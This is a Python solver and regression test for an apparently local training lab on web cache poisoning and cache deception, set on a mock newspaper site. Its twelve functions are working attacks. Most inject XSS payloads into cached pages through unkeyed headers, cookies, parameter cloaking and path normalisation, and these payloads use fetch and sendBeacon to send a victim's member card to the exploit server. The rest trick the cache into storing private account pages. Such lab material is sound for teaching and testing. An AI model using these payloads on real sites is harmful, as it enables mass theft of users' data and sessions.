#!/usr/bin/env python3
"""Solves every challenge of the Web cache lab the intended way, over HTTP only.

    python3 labs/cache-poisoning/tests/solve.py                 # all twelve
    python3 labs/cache-poisoning/tests/solve.py cloak notfound  # only these

Late Edition is a newspaper behind a real cache. Poisoning means getting the cache to keep an
answer with something of mine in it and waiting for a reader to be given that copy. Deceiving
means getting a reader's own page kept under an address I can ask for too. The readers are
the lab's: each opens the page they always read, or the page I send them. It is the lab's
regression test and, read top to bottom, a compact walkthrough. Spoilers.
"""
import json
import os
import random
import sys
import time
import urllib.parse

sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..", "..", "tests"))
from labkit import Client, FLAG_RE  # noqa: E402

LAB = "cache-poisoning"
APP = os.environ.get("CACHE_POISONING_APP_URL", "http://127.0.0.1:8520")
EXPLOIT = os.environ.get("CACHE_POISONING_EXPLOIT_URL", "http://localhost:8521")
READER = os.environ.get("CACHE_POISONING_READER_URL", "http://127.0.0.1:8522")
URLS = [APP, EXPLOIT, READER]

JSON = {"Accept": "application/json"}
MINE = "//" + EXPLOIT.split("//", 1)[1]              # my server without its scheme: //localhost:8521
server = Client(EXPLOIT)


def need(condition, message):
    if not condition:
        raise AssertionError(message)


def one_flag(text, what):
    found = set(FLAG_RE.findall(text))
    need(len(found) == 1, "%s: expected one flag, found %d in %r" % (what, len(found), text[-300:]))
    return found.pop()


def fresh():
    """A name nobody has asked the cache for."""
    return "zz%06d" % random.randrange(10 ** 6)


def ask(path, headers=None, base=APP):
    """One request with no cookies and no redirects followed, the address sent exactly as written."""
    return Client(base, follow=False).get(path, headers=headers or {})


def store(path, body, kind="text/html; charset=utf-8"):
    saved = server.post("/_/save", {"path": path, "body": body, "headers": "Content-Type: " + kind}, headers=JSON).json()
    need(saved.get("ok"), "the page was not stored: %r" % saved)
    return path


def thief(tag):
    """A script that reads the card of whoever runs it and sends it to my server."""
    return "fetch('/members/card').then(function(r){return r.text()}).then(function(t){navigator.sendBeacon('%s/%s',t)})" % (EXPLOIT, tag)


def send(victim, path="/blank"):
    """Asks one of the lab's readers to open what they open."""
    if path == "/blank":
        store("/blank", "<!doctype html><title>Nothing</title>")
    need(server.post("/_/deliver", {"victim": victim, "path": path}, headers=JSON).json().get("ok"), "could not send %s" % victim)


def arrives(prefix, seconds=45):
    """Waits for a request on my server whose path starts so. Returns its headers and body."""
    deadline = time.monotonic() + seconds
    while time.monotonic() < deadline:
        for hit in server.get("/_/state.json").json()["hits"]:
            if hit["uri"].startswith(prefix):
                return hit["headers"], hit.get("body") or ""
        time.sleep(0.7)
    raise AssertionError("nothing arrived at %s on the exploit server" % prefix)


def poison(attack, clean, taken, seconds=50):
    """Sends the request that carries the poison, then the clean one, until the clean one is answered
    with the poisoned copy. nginx cannot be told to throw a copy away: the attack lands when the
    good copy expires, so it is repeated."""
    deadline = time.monotonic() + seconds
    while time.monotonic() < deadline:
        attack()
        reply = clean()
        if taken(reply):
            return reply
        time.sleep(1.2)
    raise AssertionError("the copy never took the poison")


def lure(victim, address, page):
    """Stores a page that sends its visitor to an address, and sends somebody to it."""
    store(page, "<!doctype html><title>The paper</title><script>location = %s</script>" % json.dumps(address))
    send(victim, page)


# 1 ---------------------------------------------------------------------------------------
def proofs():
    """The proofs are kept whoever asked for them. When the night desk has just been, its copy is handed to me."""
    closed = False
    deadline = time.monotonic() + 75
    while time.monotonic() < deadline:
        reply = ask("/proofs/today")
        if reply.status == 303:
            closed = True                      # printed for me: no copy, and I am nobody
        elif reply.status == 200:
            need(reply.headers.get("X-Cache-Status") == "HIT", "the proofs should only ever reach me as a copy")
            return one_flag(reply.text, "the proofs")
        time.sleep(2)
    raise AssertionError("the night desk never left a copy of the proofs (closed door seen: %s)" % closed)


# 2 ---------------------------------------------------------------------------------------
def host():
    """The front page loads its script from the host in X-Forwarded-Host, and the header is not part of the key."""
    server.post("/_/clear", headers=JSON)
    store("/assets/js/edition.js", thief("c-host"), "text/javascript")
    need(MINE not in ask("/?cb=" + fresh(), {"X-Forwarded-For": MINE[2:]}).text, "another header should not move the script")
    poison(lambda: ask("/", {"X-Forwarded-Host": MINE[2:]}), lambda: ask("/"), lambda reply: MINE + "/assets/js/edition.js" in reply.text)
    send("ines")
    return one_flag(arrives("/c-host")[1], "Inés's card")


# 3 ---------------------------------------------------------------------------------------
def account():
    """Anything that ends like a file is kept for a minute, and everything under /account/ is the account page."""
    name = fresh()
    need(ask("/account/%s.css" % name).status == 303, "nobody's account page should be a sign-in redirect")
    lure("marta", "%s/account/%s.css" % (APP, name), "/deliver-account")
    deadline = time.monotonic() + 40
    while time.monotonic() < deadline:
        reply = ask("/account/%s.css" % name)
        if reply.status == 200:
            return one_flag(reply.text, "Marta's account")
        time.sleep(1.5)
    raise AssertionError("Marta's account page was never kept")


# 4 ---------------------------------------------------------------------------------------
def cookie():
    """The weather page writes the edition cookie into a script. Cookies are not part of the key."""
    server.post("/_/clear", headers=JSON)
    script = "</script><script>fetch(`/members/card`).then(r=>r.text()).then(t=>navigator.sendBeacon(`%s/c-cookie`,t))</script>" % EXPLOIT
    need('var EDITION = "x\\"y";' in ask("/weather?cb=" + fresh(), {"Cookie": 'edition=x"y'}).text, "a quote should arrive with a backslash in front")
    sent = {"Cookie": "edition=" + urllib.parse.quote(script, safe="")}
    poison(lambda: ask("/weather", sent), lambda: ask("/weather"), lambda reply: "/c-cookie" in reply.text)
    send("jonas")
    return one_flag(arrives("/c-cookie")[1], "Jonás's card")


# 5 ---------------------------------------------------------------------------------------
def campaign():
    """A section is kept by its page number alone, and prints the whole address it was asked for into a link."""
    server.post("/_/clear", headers=JSON)
    tag = "\"><script>fetch('/members/card').then(r=>r.text()).then(t=>navigator.sendBeacon('%s/c-campaign',t))</script>" % EXPLOIT
    poison(lambda: ask("/section/coast?utm_content=" + tag), lambda: ask("/section/coast"), lambda reply: "/c-campaign" in reply.text)
    send("olalla")
    return one_flag(arrives("/c-campaign")[1], "Olalla's card")


# 6 ---------------------------------------------------------------------------------------
def outage():
    """Whatever the newsroom answers about the classifieds is kept, an error included. A header changes the method."""
    def incidents():
        page = ask("/status").text
        return page.count("<b>Incident "), "Still open." in page, page

    # the monitor runs when the status page is opened. Start from a page that is up and no incident open
    deadline = time.monotonic() + 40
    while time.monotonic() < deadline:
        before, still_open, page = incidents()
        if not still_open and ask("/classifieds").status == 200:
            break
        time.sleep(2)
    need(before > 0 or not FLAG_RE.search(page), "the status page shows a reference with no incident")
    poison(lambda: ask("/classifieds", {"X-HTTP-Method-Override": "DELETE"}), lambda: ask("/classifieds"), lambda reply: reply.status == 405)
    deadline = time.monotonic() + 20
    while time.monotonic() < deadline:
        now, _, page = incidents()
        if now > before:
            return one_flag(page, "the incident")
        time.sleep(1.5)
    raise AssertionError("the monitor never saw the page down")


# 7 ---------------------------------------------------------------------------------------
def redirect():
    """The old crossword pages send https visitors to http on the host they are told. The redirect is kept, for the script too."""
    server.post("/_/clear", headers=JSON)
    store("/puzzle/assets/crossword.js", thief("c-redirect"), "text/javascript")
    sent = {"X-Forwarded-Proto": "https", "X-Forwarded-Host": MINE[2:]}
    need(ask("/puzzle/assets/crossword.js?cb=" + fresh(), {"X-Forwarded-Host": MINE[2:]}).status == 200, "one header alone should not redirect")
    poison(lambda: ask("/puzzle/assets/crossword.js", sent), lambda: ask("/puzzle/assets/crossword.js"),
           lambda reply: reply.status == 301 and (reply.headers.get("Location") or "").startswith(EXPLOIT + "/puzzle/assets/"))
    send("bruno")
    return one_flag(arrives("/c-redirect")[1], "Bruno's card")


# 8 ---------------------------------------------------------------------------------------
def vary():
    """The letters page is kept once per User-Agent. A picture in a letter tells me Pilar's, and then the copy I poison is hers."""
    server.post("/_/clear", headers=JSON)
    store("/pic.png", "not a picture", "image/png")
    Client(APP).post("/letters", {"name": "A reader", "town": "Mill Lane", "text": "Is this the bridge?", "picture": EXPLOIT + "/pic.png"})
    agent = None
    for _ in range(4):                          # her copy of the page may be up to fifteen seconds old
        send("pilar")
        try:
            headers, _ = arrives("/pic.png", 18)
            agent = headers.get("User-Agent") or headers.get("user-agent")
            break
        except AssertionError:
            continue
    need(agent, "Pilar's browser never asked for the picture")
    store("/l.js", thief("c-vary"), "text/javascript")
    sent = {"User-Agent": agent, "X-Forwarded-Prefix": '"><script src=%s/l.js></script><i x="' % MINE}
    need(MINE + "/l.js" not in ask("/letters").text, "the letters page already carries my script")
    poison(lambda: ask("/letters", sent), lambda: ask("/letters", {"User-Agent": agent}), lambda reply: MINE + "/l.js" in reply.text)
    need(MINE + "/l.js" not in ask("/letters", {"User-Agent": "Mozilla/5.0 somebody else"}).text, "the copy of another browser should be clean")
    send("pilar")
    return one_flag(arrives("/c-vary")[1], "Pilar's card")


# 9 ---------------------------------------------------------------------------------------
def cloak():
    """The tide script is kept by its first callback, and written with its last."""
    server.post("/_/clear", headers=JSON)
    code = "fetch('/members/card').then(r=>r.text()).then(t=>navigator.sendBeacon('%s/c-cloak',t));showTides" % EXPLOIT
    path = "/js/tides.js?callback=showTides&callback=" + urllib.parse.quote(code, safe="")
    poison(lambda: ask(path), lambda: ask("/js/tides.js?callback=showTides"), lambda reply: "/c-cloak" in reply.text)
    send("xoan")
    return one_flag(arrives("/c-cloak")[1], "Xoán's card")


# 10 --------------------------------------------------------------------------------------
def notfound():
    """A missing page shows the address as it was written, and is kept under the address tidied up."""
    server.post("/_/clear", headers=JSON)
    store("/n.js", thief("c-notfound"), "text/javascript")
    tag = "<script/src=%s/n.js></script>" % MINE
    # every slash in the tag opens a folder that has to be closed again, a doubled one counts once
    folders = len([part for part in tag.split("/") if part != ""])
    path = "/" + tag + "/.." * folders + "/archive/1998"
    poison(lambda: ask(path), lambda: ask("/archive/1998"), lambda reply: reply.status == 404 and tag in reply.text)
    send("anxo")
    return one_flag(arrives("/c-notfound")[1], "Anxo's card")


# 11 --------------------------------------------------------------------------------------
def static():
    """Nothing under /newsroom/ is kept. The cache decides that after decoding the address, and the newsroom never decodes it."""
    name = fresh()
    need(ask("/newsroom/desk/%s.css" % name).headers.get("X-Cache-Status") is None, "the newsroom should be out of the cache's reach")
    lure("rosalia", "%s/newsroom/desk/..%%2f..%%2fstatic/%s" % (APP, name), "/deliver-static")
    deadline = time.monotonic() + 40
    while time.monotonic() < deadline:
        reply = ask("/static/" + name)
        if reply.status == 200:
            return one_flag(reply.text, "the editor's desk")
        time.sleep(1.5)
    raise AssertionError("the desk was never kept")


# 12 --------------------------------------------------------------------------------------
def reader():
    """The Reader sends its pass in a header, so a link carries nothing. Its own script builds an address from the page's."""
    name = fresh()
    need(ask("/api/me/%s.css" % name, base=READER).status == 401, "the API should want a pass")
    lure("carme", "%s/read?issue=../me/%s.css" % (READER, name), "/deliver-reader")
    deadline = time.monotonic() + 40
    while time.monotonic() < deadline:
        reply = ask("/api/me/%s.css" % name, base=READER)
        if reply.status == 200:
            return one_flag(reply.text, "Carme's pass")
        time.sleep(1.5)
    raise AssertionError("Carme's profile was never kept")


CHALLENGES = [
    ("proofs", proofs), ("host", host), ("account", account), ("cookie", cookie), ("campaign", campaign), ("outage", outage),
    ("redirect", redirect), ("vary", vary), ("cloak", cloak), ("notfound", notfound), ("static", static), ("reader", reader),
]


def isolation():
    """What must not work: each rule of the cache gives away what it gives away and nothing else."""
    problems = []

    def check(condition, message):
        if not condition:
            problems.append(message)

    me = Client(APP)
    me.post("/join", {"username": "t" + fresh(), "password": "Thursday-2026x"})
    need("Delivery code" in me.get("/account").text, "could not subscribe")
    session = {"Cookie": "; ".join("%s=%s" % (cookie.name, cookie.value) for cookie in me.jar)}

    # the card and the newsroom are never kept, whatever the address ends in
    name = fresh()
    for path in ("/members/card", "/members/card/%s.css" % name, "/members/card?%s.css" % name):
        mine = ask(path, session)
        check(mine.headers.get("X-Cache-Status") is None, "%s goes through the cache" % path)
        check(ask(path).status in (303, 404), "%s is handed to somebody with no session" % path)
    check(ask("/members/card/%s.css" % name, session).status == 404, "the card has more than one address")
    check(ask("/members/card/..%%2f..%%2fstatic/%s" % name, session).status == 404, "the card answers under a folder")
    check(ask("/static/" + name).status == 404, "the card was kept as a file")

    # the account is kept as a file only when the path ends like one
    ask("/account?%s.css" % name, session)
    check(ask("/account?%s.css" % name).status == 303, "the account is kept by its query string")
    ask("/account", session)
    check(ask("/account").status == 303, "the account is kept as it is")

    # each page answers to its own trick only
    for path, headers, mark in (
        ("/weather?cb=" + name, {"X-Forwarded-Host": "zqx.example"}, "zqx.example"),
        ("/tides?cb=" + name, {"X-Forwarded-Host": "zqx.example", "X-Forwarded-Prefix": "zqxprefix", "Cookie": "edition=zqxcookie"}, "zqx"),
        ("/?cb=" + name, {"Cookie": "edition=zqxcookie", "X-Forwarded-Prefix": "zqxprefix"}, "zqx"),
        ("/letters?cb=" + name, {"X-Forwarded-Host": "zqx.example", "Cookie": "edition=zqxcookie"}, "zqx"),
        ("/classifieds?cb=" + name, {"X-Forwarded-Host": "zqx.example", "X-Forwarded-Prefix": "zqxprefix", "Cookie": "edition=zqxcookie"}, "zqx"),
    ):
        check(mark not in ask(path, headers).text, "%s shows a header it should not" % path)

    # a changed method is an error everywhere, and is kept only where everything is kept
    other = fresh()
    check(ask("/weather?cb=" + other, {"X-HTTP-Method-Override": "DELETE"}).status == 405, "the method header is ignored on the weather page")
    check(ask("/weather?cb=" + other).status == 200, "an error was kept for the weather page")

    # an address tidied into a real page does not replace the page
    ask("/<b>zqx</b>/../../weather")
    check("<b>zqx" not in ask("/weather").text, "a missing page replaced the weather")
    ask("/<b>zqx</b>/../../section/valley")
    check("<b>zqx" not in ask("/section/valley").text, "a missing page replaced a section")

    # the Reader: a pass is always wanted, and only an address that ends like a file is kept
    made = Client(READER).request("POST", "/api/pass", json_body={"name": "Tester"}).json()
    passed = {"X-Reader-Pass": made["pass"]}
    check(ask("/api/me", passed, READER).status == 200 and ask("/api/me", base=READER).status == 401, "the Reader keeps /api/me as it is")
    check(ask("/api/issues/2026-52", passed, READER).status == 200 and ask("/api/issues/2026-52", base=READER).status == 401, "the Reader keeps issues")
    check(ask("/api/me/%s.css" % name, {"X-Reader-Pass": "0" * 40}, READER).status == 401, "the Reader takes any pass")

    # readers' doors do not open without their key
    check(ask("/visit?as=marta&pass=" + "0" * 64).status == 403, "Marta's door opens without its key")
    return problems


def solve_all(only=None):
    """Returns (challenge, flag, seconds, error) rows, plus one row per isolation problem."""
    results = []
    for slug, solver in CHALLENGES:
        if only and slug not in only:
            continue
        started = time.monotonic()
        try:
            flag = solver()
            error = None if flag and FLAG_RE.fullmatch(flag) else "no flag came back"
        except Exception as problem:  # noqa: BLE001
            flag, error = None, "%s: %s" % (type(problem).__name__, problem)
        results.append((slug, flag, time.monotonic() - started, error))
    if not only:
        try:
            problems = isolation()
        except Exception as problem:  # noqa: BLE001
            problems = ["%s: %s" % (type(problem).__name__, problem)]
        results += [("isolation", None, 0.0, problem) for problem in problems]
    return results


if __name__ == "__main__":
    failed = 0
    for slug, flag, seconds, error in solve_all(set(sys.argv[1:])):
        if error:
            failed += 1
        print("%-4s %-10s %5.1fs  %s" % ("FAIL" if error else "ok", slug, seconds, error or flag or ""))
    sys.exit(1 if failed else 0)
